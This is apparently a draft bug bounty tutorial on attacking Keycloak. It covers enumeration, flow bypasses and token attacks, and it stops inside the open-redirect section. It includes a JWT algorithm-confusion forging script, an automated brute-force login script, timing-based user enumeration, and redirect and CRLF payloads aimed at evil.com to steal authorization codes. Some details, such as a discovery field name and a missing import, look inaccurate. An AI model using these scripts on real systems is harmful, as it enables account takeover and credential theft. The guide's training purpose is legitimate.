---
title: "Keycloak security mastery lab"
date: 2026-07-17T11:01:07+01:00
tags: ["bug-bounty", "keycloak", "iam", "oidc", "oauth"]
image: ../cloud/abstract.png
author: "hxuu"
draft: true
description: "a hands-on bug bounty training guide for keycloak identity and access management. covers protocol foundations, fingerprinting, auth flow exploitation, token attacks, SSRF, account takeover chains, and more."
---

# keycloak security mastery lab

a hands-on bug bounty training guide for keycloak identity and access management. every section has theory, attack surface mapping, sources/sinks, practical exercises, and CVE references.

---

## table of contents

- [protocol foundations](#protocol-foundations)
- [fingerprinting & recon](#fingerprinting--recon)
- [authentication flow exploitation](#authentication-flow-exploitation)
- [oauth 2.0 / oidc token attacks](#oauth-20--oidc-token-attacks)
- [jwt algorithm confusion & token manipulation](#jwt-algorithm-confusion--token-manipulation)
- [brute force & credential attacks](#brute-force--credential-attacks)
- [csrf & session attacks](#csrf--session-attacks)
- [open redirect & uri validation attacks](#open-redirect--uri-validation-attacks)
- [ssrf via keycloak](#ssrf-via-keycloak)
- [identity brokering attacks](#identity-brokering-attacks)
- [fine-grained authorization (uma) attacks](#fine-grained-authorization-uma-attacks)
- [user federation & ldap attacks](#user-federation--ldap-attacks)
- [admin console & api attacks](#admin-console--api-attacks)
- [client registration & policy bypass](#client-registration--policy-bypass)
- [token exchange exploitation](#token-exchange-exploitation)
- [cookie & session management attacks](#cookie--session-management-attacks)
- [password policy & enforcement bypass](#password-policy--enforcement-bypass)
- [event system & information leakage](#event-system--information-leakage)
- [clickjacking & browser security header bypass](#clickjacking--browser-security-header-bypass)
- [host header attacks](#host-header-attacks)
- [theme & ui customization attacks](#theme--ui-customization-attacks)
- [cryptographic weaknesses](#cryptographic-weaknesses)
- [side-channel & timing attacks](#side-channel--timing-attacks)
- [session & token lifecycle attacks](#session--token-lifecycle-attacks)
- [account takeover chains](#account-takeover-chains)
- [multi-tenancy & realm isolation](#multi-tenancy--realm-isolation)
- [supply chain & configuration drift](#supply-chain--configuration-drift)
- [advanced attack chains](#advanced-attack-chains)
- [bug bounty reporting templates](#bug-bounty-reporting-templates)
- [quick reference cheat sheet](#quick-reference-cheat-sheet)

---

## protocol foundations

before we touch any keycloak instance, let me give you the mental model. keycloak is an identity broker that speaks a lot of protocols — OAuth 2.0, OIDC, SAML 2.0 — and each one of those is an attack surface. let's start with the grant types, because that's where the money is.

### oauth 2.0 grant types in keycloak

keycloak implements these grant types at the token endpoint (`/realms/{realm}/protocol/openid-connect/token`):

| Grant Type | `grant_type` Value | Use Case | Security Notes |
|---|---|---|---|
| Authorization Code | `authorization_code` | Browser-based apps | Most secure; supports PKCE (S256). Default for admin/account consoles. |
| Client Credentials | `client_credentials` | Service-to-service, no user | No refresh token returned. Used for machine accounts. |
| Password (ROPC) | `password` | Legacy, first-party apps only | Exposes credentials directly. Should be disabled via client policies. |
| Refresh Token | `refresh_token` | Token renewal | Rotation can be enforced. Reuse detection prevents replay. |
| Device Authorization | `urn:ietf:params:oauth:grant-type:device_code` | Smart TV, CLI tools | User code displayed on device, approved on auth server. |
| Token Exchange | `urn:ietf:params:oauth:grant-type:token-exchange` | Delegation/impersonation | V2 (default): internal-to-internal only. V1 (legacy): includes external tokens. |
| JWT Bearer | `urn:ietf:params:oauth:grant-type:jwt-bearer` | SAML/OIDC bearer assertion | IdP-initiated SSO, identity assertions. |
| CIBA | `urn:openid:params:grant-type:ciba` | Browserless (ATM, IoT) | Push mode only. `auth_req_id` polling. |
| Pre-Authorized Code | `pre-authorized_code` | OID4VCI (verifiable credentials) | Experimental. Used with OID4VCI issuance. |
| UMA Ticket | `uma-ticket` | Authorization Services | Resource-server requests permission tickets. |

**where things get interesting:**
- **source:** token endpoint accepts `grant_type` parameter
- **sink:** token issuance, session creation
- **attack:** test if ROPC can be enabled on clients where it shouldn't be. test if token exchange can be abused for privilege escalation.

### openid connect endpoints

keycloak exposes these OIDC endpoints per realm at `/realms/{realm}/.well-known/openid-configuration`:

| Endpoint | Path | Purpose |
|---|---|---|
| Authorization | `/realms/{realm}/protocol/openid-connect/auth` | Initiates OIDC flows (browser redirect) |
| Token | `/realms/{realm}/protocol/openid-connect/token` | Token issuance (code exchange, refresh, ROPC, client_credentials) |
| Token Introspection | `/realms/{realm}/protocol/openid-connect/token/introspect` | Token validation (requires client authentication) |
| Token Revocation | `/realms/{realm}/protocol/openid-connect/revoke` | Token revocation |
| UserInfo | `/realms/{realm}/protocol/openid-connect/userinfo` | Returns claims about the authenticated user |
| End Session | `/realms/{realm}/protocol/openid-connect/logout` | RP-initiated logout |
| JWK Set | `/realms/{realm}/protocol/openid-connect/certs` | Public keys for token verification |
| Registration | `/realms/{realm}/clients-registrations/openid-connect` | Dynamic client registration (RFC 7591) |
| Device Authorization | `/realms/{realm}/protocol/openid-connect/auth/device` | Device code flow |
| Backchannel Authentication | `/realms/{realm}/protocol/openid-connect/ext/ciba/backchannel` | CIBA flow |
| PAR | `/realms/{realm}/protocol/openid-connect/ext/par/request` | Pushed Authorization Requests |
| Pushed Logout | `/realms/{realm}/protocol/openid-connect/logout/pushed` | Back-channel logout initiation |

**keycloak also throws in SAML endpoints:**
- SAML Descriptor: `/realms/{realm}/protocol/saml/descriptor`
- SAML Login/Logout/Assertion Consumer: `/realms/{realm}/protocol/saml`

**what to look for:**
- `.well-known/openid-configuration` dumps everything — all supported grant types, scopes, claim types, code challenge methods, client authentication methods. this is a passive recon goldmine, don't sleep on it.
- every endpoint is a potential injection point for malformed tokens, parameter pollution, and flow confusion attacks.

### saml 2.0 support

keycloak handles full SAML 2.0 as both IdP and SP:

| Binding | Attack Vector |
|---|---|
| HTTP-POST | XML Signature Wrapping, assertion injection |
| HTTP-Redirect | Query parameter injection, signature stripping |
| HTTP-Artifact | Artifact resolution poisoning |

**where things break:**
- **source:** SAML POST binding receives XML in form body
- **sink:** assertion processing, user login
- **attack:** XML Signature Wrapping (XSW) if the SAML parser doesn't validate assertion references properly. check for assertion replay if not checking `NotOnOrAfter`.

### keycloak session architecture

keycloak maintains three session types:
1. **SSO Session (Browser Session):** Created on first authentication. Stored in Keycloak DB/cache. Tied to browser via `KEYCLOAK_IDENTITY` and `KEYCLOAK_SESSION` cookies.
2. **Client Session:** Per-client session within the SSO session. Stores tokens and session state.
3. **Authentication Session:** Temporary session during login flow. Destroyed after authentication completes. Used by `SessionCodeChecks` to bind `session_code` and `execution` parameters.

**the session lifecycle:**
```
Browser → Authorization Endpoint → Authentication Session created
  → Login Actions Service (authenticate/register/reset-credentials)
    → Session Code Checks validate session_code + execution
  → On success: SSO Session created → ID Token + Access Token + Refresh Token issued
  → Browser stores KEYCLOAK_IDENTITY (FEDERATION scope) and KEYCLOAK_SESSION (FEDERATION_JS scope)
  → Subsequent requests authenticate via cookie → TokenVerifier validates signature
```

---

## fingerprinting & recon

so you found a keycloak instance. now what? let's figure out what we're dealing with.

### am i talking to keycloak?

**lab: identify keycloak by cookie names**

after authenticating, inspect response headers for:
```
Set-Cookie: KEYCLOAK_IDENTITY=...; path=/auth/realms/...
Set-Cookie: KEYCLOAK_SESSION=...; path=/auth/realms/...
Set-Cookie: KEYCLOAK_REMEMBER_ME=...  (if remember-me is enabled)
```

the `KEYCLOAK_IDENTITY` cookie is a JWT with `iss`, `sub`, `aud`, `exp`, `iat`, `session_state` claims.

**lab: identify keycloak by url patterns**

keycloak has a very specific URL fingerprint:
```
/auth/realms/{realm}
/auth/realms/{realm}/.well-known/openid-configuration
/auth/realms/{realm}/protocol/openid-connect/auth
/auth/realms/{realm}/protocol/saml/descriptor
/auth/admin/
/auth/realms/master/protocol/openid-connect/auth  (admin console)
/auth/realms/{realm}/account  (account console)
/auth/realms/{realm}/login-actions/registration
/auth/realms/{realm}/login-actions/reset-credentials
```

**lab: identify keycloak by jwt content**

decode any JWT from the target. look for:
```json
{
  "resource_access": {"client-name": {"roles": [...]}}  // Keycloak-specific claim
  "scope": "openid email profile",                       // OIDC scope claim
  "iss": "https://target.com/auth/realms/master"         // Realm in issuer
}
```

**lab: identify keycloak by page source**

search HTML source for:
```html
<meta name="keycloak-version" content="..." />
<script src=".../auth/resources/..."/>
<link href=".../auth/resources/..."/>
```

### version identification

**lab: version via admin api (authenticated)**

```bash
# Requires valid admin JWT token
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/serverinfo | jq '.systemInfo.version'
```

**why this matters:** different versions have different CVEs. cross-reference against:
- https://repology.org/project/keycloak/cves
- https://www.cvedetails.com/version-list/16498/37999/1/Keycloak-Keycloak.html

**lab: version fingerprinting via endpoint behavior**

newer versions support features older ones don't. test for:
- DPoP support (added in 18+)
- Pushed Authorization Requests (added in 18+)
- CIBA push mode (added in 19+)
- OID4VCI (experimental in 25+)
- Passkeys Conditional UI (added in 22+, deprecated 26.3)
- Verifiable Credentials (added in 26+)

### realm enumeration

**lab: enumerate realms via http**

```bash
# Valid realm returns 200 with realm JSON
curl -s -o /dev/null -w "%{http_code}" https://target.com/auth/realms/master  # 200
curl -s -o /dev/null -w "%{http_code}" https://target.com/auth/realms/nonexistent  # 404

# Wordlist-based enumeration with Burp Intruder
# Use common realm names: master, admin, company, sso, production, dev, staging, demo
```

**source/sink:**
- **source:** HTTP response status codes and content-length
- **sink:** valid realm names used to construct further attacks
- **vulnerability:** realm names may leak organizational structure

### client id enumeration

**lab: enumerate client ids**

the authorization endpoint reveals client_ids through different response lengths:
```bash
# Valid client_id produces a login form (larger response)
# Invalid client_id produces an error page (smaller response)

# Standard authorization request
curl "https://target.com/auth/realms/{realm}/protocol/openid-connect/auth?\
client_id=TARGET_CLIENT&\
redirect_uri=https://app.example.com/callback&\
response_type=code&\
scope=openid&\
state=RANDOM"

# Compare response lengths. Valid clients return ~2451 bytes (login page)
# Invalid clients return different sizes (error page)
```

**default client ids to test:**
| Client ID | Purpose |
|---|---|
| `account` | User account management |
| `account-console` | Account web console |
| `admin-cli` | Admin CLI |
| `admin-console` | Admin web console |
| `broker` | Identity brokering |
| `master-realm` | Master realm admin |
| `security-admin-console` | Security admin console |
| `toleration` | Internal |

**lab: client access types**

each client has an access type:
- **Public:** No secret needed. Can initiate login. (e.g., `account-console`)
- **Confidential:** Has a `client_secret`. Can initiate login. Used for server-side apps.
- **Bearer-Only:** No secret needed for token validation. Cannot initiate login. Used for APIs.

**attack:** if you find a `client_secret` leaked in source code, JS files, or `.env` files, you can:
1. Exchange authorization codes for tokens
2. Use client_credentials grant to get service account tokens
3. Perform token exchange

### scope enumeration

**lab: enumerate scopes**

```bash
# Add scopes to the authorization request and check for changes in the consent screen
curl "https://target.com/auth/realms/{realm}/protocol/openid-connect/auth?\
client_id=account-console&\
redirect_uri=https://target.com/auth/realms/{realm}/account/\
&response_type=code&\
scope=openid+profile+email+address+phone+offline_access+uma_authorization+microprofile-jwt&\
state=RANDOM"
```

**default scopes in keycloak:**
| Scope | Claims |
|---|---|
| `openid` | `sub` |
| `profile` | `name`, `family_name`, `given_name`, `middle_name`, `nickname`, `preferred_username`, `profile`, `picture`, `website`, `gender`, `birthdate`, `zoneinfo`, `locale`, `updated_at` |
| `email` | `email`, `email_verified` |
| `address` | `address` |
| `phone` | `phone_number`, `phone_number_verified` |
| `offline_access` | Offline refresh tokens |
| `uma_authorization` | UMA permission tickets |
| `web-origins` | Allowed CORS origins |
| `role_list` | Role mappings |
| `microprofile-jwt` | Groups claim |

**attack:** concatenating scopes forces keycloak to grant additional claims:
```
scope=openid+email+phone+profile+offline_access
```
this reveals user email, phone, profile data, and issues long-lived offline tokens if the user has the role.

### identity provider enumeration

**lab: enumerate configured idps**

```bash
# Enumerate IDP aliases
curl -s https://target.com/auth/realms/{realm}/broker/{idp_alias}/endpoint | head -1
# Returns 302 to the IdP login page if configured
# Returns 404 if not configured
```

**default idp aliases to test:**
| Alias | Provider |
|---|---|
| `github` | GitHub |
| `google` | Google |
| `facebook` | Facebook |
| `twitter` | Twitter |
| `microsoft` | Microsoft/Azure AD |
| `linkedin` | LinkedIn |
| `gitlab` | GitLab |
| `instagram` | Instagram |
| `bitbucket` | Bitbucket |
| `stackoverflow` | Stack Overflow |
| `paypal` | PayPal |
| `openshift` | OpenShift |

**attack:** idp enumeration reveals the target's technology stack and potential SSO trust relationships. a misconfigured idp can be exploited for account takeover via the first-broker-login flow.

### service discovery

**lab: port scanning**

default keycloak ports (WildFly distribution):
| Port | Protocol | Purpose |
|---|---|---|
| 8080 | HTTP | Main application (default) |
| 8443 | HTTPS | Main application with TLS |
| 9990 | HTTP | Management console (WildFly) |
| 9993 | HTTPS | Management console (TLS) |
| 7600 | TCP | Infinispan/JDG |
| 45700 | TCP | JGroups |

**lab: admin console exposure**

```
https://target.com/auth/admin/
```

if this is accessible without VPN/IP restriction, that's a high-severity finding. the admin console gives full control over all realms, users, clients, and configurations.

---

## authentication flow exploitation

keycloak's auth flows are directed acyclic graphs (DAGs) of executions. sounds fancy but it's really just a decision tree with some quirks.

### flow architecture

keycloak authentication flows look like this:

```
Flow: Browser Flow (realm default)
├── Cookie (Alternative) - Checks KEYCLOAK_IDENTITY cookie for SSO
├── Kerberos (Alternative) - SPNEGO authentication
├── Identity Provider Redirector (Alternative) - Redirects to external IDP
└── Forms (Required, sub-flow)
    ├── Username Password Form (Alternative)
    └── Browser Conditional 2FA (Conditional sub-flow)
        ├── OTP Form (Alternative)
        ├── WebAuthn (Alternative)
        ├── WebAuthn Passwordless (Alternative)
        └── Recovery Codes (Alternative)
```

**requirement types:**
- **Required:** ALL must succeed. Cannot be skipped.
- **Alternative:** First to succeed is sufficient. Others tried if one fails.
- **Disabled:** Not executed.
- **Conditional:** Boolean condition gates execution of a sub-flow.

### flow bypass via alternative execution logic

**lab: understanding alternative execution**

the `DefaultAuthenticationFlow` processes alternative executions as follows:
1. Process first alternative. If it returns a challenge (form), return it to user.
2. If it returns failure, mark as `ATTEMPTED` and try the next alternative.
3. If all alternatives fail, the flow fails.

**attack:** if an admin adds a strong 2FA method (WebAuthn) as an Alternative alongside OTP, and the user doesn't have WebAuthn configured, the flow falls through to OTP. check if any weak alternative exists that can be exploited.

**lab: conditional sub-flow bypass**

conditional sub-flows use these conditions:
- `ConditionalUserAttributeValue` - User attribute check
- `ConditionalUserConfiguredAuthenticator` - Credential check
- `ConditionalRoleAuthenticator` - Role check
- `ConditionalClientScopeAuthenticator` - Client scope check
- `ConditionalLoaAuthenticator` - Level of assurance (ACR) check
- `ConditionalSubFlowExecutedAuthenticator` - Prior sub-flow execution check

**attack:** if a conditional sub-flow uses `ConditionalRoleAuthenticator` and the user can manipulate their role (e.g., via a separate vulnerability), they can bypass the condition.

### registration flow exploitation

**lab: self-registration testing**

```
https://target.com/auth/realms/{realm}/login-actions/registration?\
client_id={realm}&\
tab_id={session_code}
```

**attack vectors:**
1. **Hidden registration:** Even if the UI hides the registration link, the endpoint may still work.
2. **Email verification bypass:** If email verification is disabled, create accounts with arbitrary emails.
3. **Mass registration:** If no CAPTCHA/rate-limit, automate account creation.
4. **Required actions abuse:** After registration, force required actions (e.g., password change, email verification) to create denial-of-service.

**lab: registration form injection**

the registration form uses FreeMarker templates. if the theme allows custom templates:
```
/home/hxuu/personal/keycloak/themes/{theme-name}/login/register.ftl
```

**attack:** SSTI (Server-Side Template Injection) via FreeMarker if user input reaches template rendering without sanitization. FreeMarker supports `${...}` expressions that can access Java objects.

### reset credentials flow

**lab: reset flow session handling**

the reset credentials flow uses `fork()` to create a new browser flow:
1. User submits email on reset form
2. `ResetCredentialEmail` action token is generated with lifespan
3. Email link leads to `/login-actions/reset-credentials` with `key` parameter
4. New browser flow created via `fork()`
5. User sets new password

**attack vectors:**
1. **Session fixation via fork:** the `fork()` mechanism clones the authentication session. if the session ID is predictable or the fork doesn't properly bind to the original session, session fixation may be possible.
2. **Action token abuse:** action tokens have configurable lifespans. if long-lived (default 12 hours for admin-generated), they can be replayed.
3. **Email enumeration:** different error messages for existing vs. non-existing emails.

**lab: email enumeration via reset**

```bash
# Existing email: different response than non-existing
curl -s -o /dev/null -w "%{http_code}\n%{size_download}" \
  -X POST "https://target.com/auth/realms/{realm}/login-actions/reset-credentials" \
  -d "username=existing@example.com&execution=..."

curl -s -o /dev/null -w "%{http_code}\n%{size_download}" \
  -X POST "https://target.com/auth/realms/{realm}/login-actions/reset-credentials" \
  -d "username=nonexistent@example.com&execution=..."
```

### first broker login flow

**lab: broker flow execution**

the first broker login flow runs when a user logs in via an external IdP for the first time:
1. `IdpDetectExistingBrokerUser` - Check if user exists
2. `IdpCreateUserIfUnique` - Create new user if unique
3. `IdpReviewProfile` - Show profile review form
4. `IdpEmailVerification` - Verify email
5. `IdpConfirmLink` / `IdpAutoLink` - Link accounts
6. `IdpUsernamePasswordForm` - Link to existing account

**attack vectors:**
1. **Auto-linking bypass:** if `IdpAutoLink` is configured, any IdP identity auto-links without user confirmation.
2. **Account takeover via IdP:** if the first-broker-login flow doesn't verify email ownership, an attacker can register an IdP account with a victim's email and have it auto-linked.
3. **Flow confusion:** if the flow allows both "create new user" and "link to existing" simultaneously, an attacker may race to create an account.

### direct access grant (ropc) flow

**lab: ropc token issuance**

```bash
# ROPC flow - sends credentials directly
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=password&\
       client_id={client_id}&\
       username={username}&\
       password={password}&\
       scope=openid"

# With client_secret
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=password&\
       client_id={client_id}&\
       client_secret={secret}&\
       username={username}&\
       password={password}"
```

**attack vectors:**
1. **ROPC should be disabled:** if a client allows ROPC, it bypasses browser-based security controls (CSRF tokens, CAPTCHA, conditional UI).
2. **MFA bypass:** ROPC uses its own flow (`Direct Access Grant Flow`) which may not include MFA steps configured in the Browser flow.
3. **Rate limiting bypass:** ROPC doesn't have the same CSRF protections as browser flows.

---

## oauth 2.0 / oidc token attacks

this is where things get fun. tokens are the keys to the kingdom, and keycloak gives you a lot of them.

### authorization code interception

**lab: authorization code replay**

```bash
# 1. Intercept the authorization code from the redirect
GET https://app.example.com/callback?code=AUTH_CODE&state=STATE

# 2. Exchange it (valid for only 60 seconds by default - DEFAULT_ACCESS_CODE_LIFESPAN)
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=authorization_code&\
       code={AUTH_CODE}&\
       redirect_uri=https://app.example.com/callback&\
       client_id={client_id}"

# 3. If PKCE is not enforced, try with a different redirect_uri
```

**key settings:**
- Default authorization code lifespan: 60 seconds (`DEFAULT_ACCESS_CODE_LIFESPAN`)
- Authorization code is one-time use
- PKCE (S256) should be enforced for public clients

**lab: pkce bypass testing**

```bash
# If PKCE is required (S256), the code_verifier must match the code_challenge
# 1. Generate code_verifier
CODE_VERIFIER=$(openssl rand -base64 32 | tr -d '=+/' | head -c 43)

# 2. Generate code_challenge
CODE_CHALLENGE=$(echo -n "$CODE_VERIFIER" | openssl dgst -sha256 -binary | base64 | tr -d '=+/')

# 3. Include in auth request
# ...&code_challenge=$CODE_CHALLENGE&code_challenge_method=S256

# 4. Include code_verifier in token request
# ...&code_verifier=$CODE_VERIFIER

# If PKCE is NOT enforced, try the plain method:
# ...&code_challenge=$CODE_VERIFIER&code_challenge_method=plain
```

### refresh token abuse

**lab: refresh token rotation testing**

```bash
# Use refresh token to get new tokens
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token" \
  -d "grant_type=refresh_token&\
       refresh_token={REFRESH_TOKEN}&\
       client_id={client_id}"

# If rotation is enabled, the old refresh token is invalidated
# If rotation is NOT enabled, the same refresh token can be reused
```

**keycloak refresh token behavior:**
- `Refresh Token Grant Type` validates: session validity, user enabled, client match
- `validateTokenReuse()` prevents replay by tracking `refreshTokenId` and `useCount`
- `verifyConfirmationBinding()` checks mTLS HoK or DPoP binding if configured
- Offline refresh tokens (`offline_access` scope) never expire and persist across sessions

**attack:**
1. **Refresh token theft:** if refresh tokens are not bound to holder-of-key, stolen tokens provide persistent access.
2. **Offline token abuse:** if `offline_access` scope is available to regular users, they get long-lived tokens that survive session logout.
3. **Refresh token replay without rotation:** if refresh token rotation is suppressed, stolen tokens provide indefinite access.

### token introspection abuse

**lab: token introspection**

```bash
# Requires client authentication (confidential client)
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/token/introspect" \
  -u "{client_id}:{client_secret}" \
  -d "token={ACCESS_TOKEN}"

# Response reveals: active, sub, client_id, scope, exp, iat, ...
```

**attack:** if you compromise a client_secret, introspect any token to learn about other users' sessions. that's a nice little privilege escalation right there.

### token revocation

**lab: token revocation testing**

```bash
# Revoke a refresh token (also revokes associated access token)
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/revoke" \
  -u "{client_id}:{client_secret}" \
  -d "token={REFRESH_TOKEN}&token_type_hint=refresh_token"

# Revoke only the access token (refresh token may still work)
curl -X POST "https://target.com/auth/realms/{realm}/protocol/openid-connect/revoke" \
  -u "{client_id}:{client_secret}" \
  -d "token={ACCESS_TOKEN}&token_type_hint=access_token"
```

---

## jwt algorithm confusion & token manipulation

this is the section where we talk about forging tokens. if you've ever wanted to feel like a movie hacker, this is your moment.

### supported algorithms

keycloak supports these signing algorithms for realm/client keys:

| Algorithm | Type | Security |
|---|---|---|
| RS256, RS384, RS512 | RSA PKCS#1 v1.5 | Default is RS256. RS512 is stronger. |
| PS256, PS384, PS512 | RSA PSS | Strongest RSA variant. |
| ES256, ES384, ES512 | ECDSA | Compact signatures. ES512 is strongest. |
| HS256, HS384, HS512 | HMAC | Secret-based. Used for INTERNAL tokens only. |

**default:** RS256 for external tokens, HS512 for internal tokens.

### algorithm confusion attack (rs256 → hs256)

**lab: algorithm confusion test**

```python
import jwt
import requests

# 1. Fetch the public RSA key
jwks = requests.get("https://target.com/auth/realms/{realm}/protocol/openid-connect/certs").json()
rsa_key = jwt.algorithms.RSAAlgorithm.from_jwk(jwks['keys'][0])

# 2. Sign a token with HS256 using the RSA public key as the HMAC secret
# This works because some libraries treat "alg": "HS256" as HMAC with the provided key
payload = {
    "sub": "admin",
    "realm_access": {"roles": ["admin"]},
    "exp": 9999999999
}

# Use the RSA public key bytes as HMAC secret
pub_key_bytes = rsa_key.public_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PublicFormat.SubjectPublicKeyInfo
)

forged_token = jwt.encode(payload, pub_key_bytes, algorithm="HS256")
print(forged_token)

# 3. Test if the server accepts it
response = requests.get(
    "https://target.com/auth/realms/{realm}/protocol/openid-connect/userinfo",
    headers={"Authorization": f"Bearer {forged_token}"}
)
print(response.status_code, response.json())
```

**mitigation:** keycloak does validate the `kid` header against registered keys, and uses the key's algorithm for verification. however, older versions or custom configurations may be vulnerable. always worth checking.

### internal token signing (hs512)

keycloak uses `INTERNAL_SIGNATURE_ALGORITHM = HS512` for internal tokens:
- Session tokens stored in cookies
- State checker tokens
- Action tokens
- Internal authentication cookies

**attack:** if the internal signing secret is compromised (e.g., via SSRF, deserialization, or config leak), all internal tokens can be forged. that's game over, basically.

### token claim manipulation

**lab: jwt claim injection**

after obtaining a valid token, decode and inspect:
```bash
# Decode without verification
echo "$TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq .

# Look for:
# - realm_access.roles (Keycloak-specific)
# - resource_access.{client}.roles (client-specific roles)
# - scope (granted scopes)
# - acr (authentication context class reference)
# - email_verified
# - groups (if configured)
# - session_state
# - iss (issuer - realm URL)
# - aud (audience)
```

**key claims to tamper with:**
| Claim | Attack |
|---|---|
| `sub` | Change subject to another user |
| `email` | Change email claim |
| `acr` | Downgrade authentication level |
| `scope` | Add scopes not originally granted |
| `realm_access.roles` | Add admin roles |
| `aud` | Change audience to target another service |
| `exp` | Extend token lifetime |
| `nbf` | Backdate token |

---

## brute force & credential attacks

sometimes the simplest attack is the best attack. keycloak has brute force protection, but is it actually turned on?

### brute force protection analysis

**lab: check if brute force protection is enabled**

```bash
# Admin API check (requires admin token)
curl -H "Authorization: Bearer $ADMIN_TOKEN" \
  https://target.com/auth/admin/realms/{realm} | jq '.bruteForceProtected'

# Default: false (DISABLED)
# Default failure factor: 30
# Default max failure wait: 900 seconds (15 minutes)
# Default wait increment: 60 seconds
# Default max delta time: 12 hours (43200 seconds)
```

**three brute force modes:**
1. **Lockout permanently:** Account disabled until admin re-enables
2. **Lockout temporarily:** Account disabled for increasing durations
3. **Lockout temporarily then permanently:** Mixed mode

**attack:** if brute force protection is disabled (default), perform unlimited login attempts. yes, really. it's off by default.

### brute force bypass techniques

**lab: csrf token extraction for automated brute force**

```python
import requests
import re

# 1. Load login page to get session_code (CSRF token)
login_page = requests.get(f"https://target.com/auth/realms/{realm}/protocol/openid-connect/auth?\
client_id={client_id}&\
redirect_uri={redirect_uri}&\
response_type=code&\
scope=openid&\
state=RANDOM")

# Extract session_code from hidden form field
session_code = re.search(r'name="session_code"\s+value="([^"]+)"', login_page.text).group(1)
execution = re.search(r'name="execution"\s+value="([^"]+)"', login_page.text).group(1)

# 2. Submit login with extracted session_code
login_response = requests.post(
    f"https://target.com/auth/realms/{realm}/login-actions/authenticate?\
execution={execution}&\
session_code={session_code}&\
tab_id=TAB_ID",
    data={
        "username": "target_user",
        "password": "attempt_password",
        "session_code": session_code,
        "execution": execution,
        "tab_id": "TAB_ID"
    },
    allow_redirects=False
)

# 3. Check for 302 redirect (success) vs 200 (failure)
print(f"Status: {login_response.status_code}")
print(f"Location: {login_response.headers.get('Location', 'No redirect')}")
```

**lab: quick login detection bypass**

the brute force protector has a "quick login check":
```java
// If login attempt happens within `quickLoginCheckMilliSeconds` (default 1000ms)
// of last failure, enforce `minimumQuickLoginWaitSeconds` (default 60s)
```

**attack:** space login attempts more than 1 second apart to avoid quick login detection. or use the `Quick Login Check Milliseconds` to find the timing window. tiny window, but exploitable.

### credential stuffing against ldap-backed users

**lab: ldap user enumeration via login response**

when keycloak uses LDAP federation, authentication errors may differ:
- Local user with wrong password: Standard error
- LDAP user with wrong password: May take longer (network latency to LDAP)
- Non-existent user: Different timing

```python
import time

users = ["admin", "user1", "user2", "test"]
for user in users:
    start = time.time()
    # Login attempt
    requests.post(f"https://target.com/auth/realms/{realm}/protocol/openid-connect/token", data={
        "grant_type": "password",
        "username": user,
        "password": "wrong",
        "client_id": client_id
    })
    elapsed = time.time() - start
    print(f"{user}: {elapsed:.3f}s")
```

---

## csrf & session attacks

keycloak has multiple CSRF protection layers. let's see which ones we can trip over.

### csrf protection mechanisms

keycloak implements multiple CSRF layers:

| Mechanism | Cookie/Token | Scope |
|---|---|---|
| Login actions CSRF | `KC_STATE_CHECKER` | Protects `/login-actions/*` endpoints |
| Welcome page CSRF | `WELCOME_STATE_CHECKER` | Protects initial admin creation |
| Account console | State cookie in hidden field | Protects account console actions |
| SecureSessionEnforce | Requires `nonce`/`state` | Client-side OIDC/OAuth CSRF |

### detachedinfostatechecker bypass

**lab: understanding state checker flow**

```python
# 1. The state_checker is a JWT stored in AUTH_DETACHED cookie
# 2. On login actions, a kc_state_checker parameter is required
# 3. The parameter is compared against currentUrlState or renderedUrlState

# Extract AUTH_DETACHED cookie
auth_detached = session.cookies.get("AUTH_DETACHED")

# Decode it (it's a JWT)
import base64, json
payload = auth_detached.split('.')[1]
# Pad for base64
payload += "=" * (4 - len(payload) % 4)
decoded = json.loads(base64.urlsafe_b64decode(payload))
print(decoded)  # Contains kc_state_checker, currentUrlState, renderedUrlState
```

**attack:** if the `AUTH_DETACHED` cookie has `SameSite=Strict` but the request originates from a different tab/window, the cookie won't be sent. however, if the attacker can set cookies (e.g., via XSS), they can inject a forged state_checker.

### session fixation

**lab: session id rotation on authentication**

```python
# 1. Note the authentication session ID before login
auth_session_before = session.cookies.get("AUTH_SESSION_ID")

# 2. Complete login
# ... login flow ...

# 3. Check if the session ID changed
auth_session_after = session.cookies.get("AUTH_SESSION_ID")

# If the session ID didn't change, this is session fixation
```

keycloak's `SessionCodeChecks` binds `session_code` and `execution` parameters, but the `AUTH_SESSION_ID` cookie itself may persist across authentication if not explicitly invalidated.

### tab-session isolation

**lab: multiple tab session sharing**

```python
# Keycloak tracks sessions per "tab" (browser tab)
# Each tab gets its own client_session_state
# The KEYCLOAK_SESSION cookie contains: {realm}/{session_id}/{client_id}/{tab_id}

# Test: Can a session from one tab be used in another?
# 1. Open login in Tab 1, get session cookies
# 2. Use those cookies in Tab 2
# 3. If session is shared, there may be no tab isolation

# The KEYCLOAK_SESSION cookie format:
# master/a1b2c3d4-e5f6-7890-abcd-ef1234567890/account-console/12345
# realm / session_id / client_id / tab_id
```

---

## open redirect & uri validation attacks

redirects are a classic web vuln. keycloak has some interesting twist on them.

### redirect uri validation

**lab: wildcard redirect uri testing**

```bash
# Check what redirect URIs are registered for a client
# Via OIDC discovery (if client is public)
curl https://target.com/auth/realms/{realm}/.well-known/openid-configuration | jq '.redirect_uris_supported'

# Common wildcard patterns:
# /admin/{realm}/console/*  (admin console - internal)
# /account/{realm}/*        (account console - internal)
# https://*.example.com/*   (wildcard subdomain)
# https://app.example.com/* (wildcard path)
```

**attack: open redirect via wildcard**

```bash
# If a client has redirect_uri = https://*.example.com/*
# Try: https://evil.example.com/callback
# Or: https://example.com@evil.com/callback (URL confusion)
# Or: https://example.com%0d%0a%0d%0aLocation:%20http://evil.com (CRLF injection)
```

### redirect uri bypass techniques

**lab: fragment-based bypass**

```bash
# If redirect_uri = https://app.example.com/callback
# Try: https://app.example.com/callback#https://evil.com
# Some parsers only check the path before the fragment
```

**lab: subdomain takeover via redirect**

```bash
# If redirect_uri = https://*.example.com/*
# And a subdomain (e.g., old.example.com) has expired DNS
# Register old.example.com, set up server to capture callback
# The authorization code will be sent to your server
```

**lab: url parsing confusion**

```python
# Different parsers handle URLs differently:
